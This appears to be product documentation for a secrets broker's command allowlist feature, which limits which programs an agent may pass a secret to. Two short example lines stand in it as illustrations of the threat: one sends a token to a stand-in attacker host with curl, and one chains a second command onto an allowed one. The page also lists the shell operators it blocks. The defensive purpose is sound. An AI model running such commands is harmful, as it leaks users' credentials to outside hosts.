# Command isolation: bounding the run path

Keylo's broker promise is **"deny before the value is read."** For API calls that promise is kept by the **egress allowlist** (API control): `call_with_secrets` only sends a secret to a listed host, and refuses any other destination before reading the value. Command isolation is the same idea for the **run** path.

## The gap it closes

`run_with_secrets` hands a secret's value to a command as an environment variable or a temporary file. Without a limit, an agent with run access can hand that value to *any* command — including one that exfiltrates it (`curl evil.com -d "$TOKEN"`). The egress allowlist doesn't help here: it guards HTTP requests **Keylo** makes, not commands the agent runs. Scope limits *which* secrets a key can use; it doesn't limit *what command* they're fed into.

## What a command allowlist does

Set a **command allowlist** on a secret (API control's run-path counterpart) and the run path will only hand it to an approved program. This is enforced in both places a key can run a command — the MCP tool `run_with_secrets` **and** `keylo run` when an access key authorizes it — so a key can't dodge the limit by dropping to the CLI:

```
keylo set deploy-key --allow-command "aws"
keylo set repo-token --allow-command "git push" --allow-command "gh"
```

A rule is a **program name**, optionally with **required leading arguments** (`aws`, `git push`, `node build.js`). The program matches by base name, so `aws`, `/usr/bin/aws` and `C:\…\aws.exe` are the same. Required arguments must lead, in order; extra arguments are fine.

A secret with **no** rules is unrestricted — command isolation is opt‑in. A secret **with** rules is denied for any other command **before its value is read**.

## Single command only

When a secret is command-limited, its command must be a **single invocation** — no shell operator that could run another program or divert the value: no `;`, `|`, `&&`, `||`, redirects (`>`/`<`), backticks, or `$(…)` substitution. This is what makes the boundary real: `aws s3 ls; curl evil` isn't "an `aws` command" at all, so it's rejected rather than allowed on the strength of its first word. If a workflow genuinely needs a pipeline, widen the policy deliberately or leave that secret unrestricted.

## What it is, and isn't

Command isolation is **defense in depth against a prompt‑injected or confused agent**, not a guarantee against an attacker who already has a shell as you — such an attacker can run their own commands regardless of Keylo. Its value is that a key scoped to a secret, plus a command allowlist, means that secret can only ever reach the one tool it's for, even if the agent is talked into misusing it. Combined with use‑only keys, redaction, and the audit log, it closes the last open path in the broker model.

## Folder floor

Like egress, a command allowlist can be set on a whole **folder** — a floor every secret in it (and its subfolders) inherits:

```
keylo folder allow-command deploy aws
keylo folder allow-command ci --command-service github
```

A secret can add its own commands on top, but can't escape the folder's. In the app, a folder's **Command control** tab (beside **API control**) does the same. This is the fastest way to lock a whole area of the vault at once: put every deploy credential under `deploy/` and limit the folder to `aws`, and no secret inside can be handed to anything else.
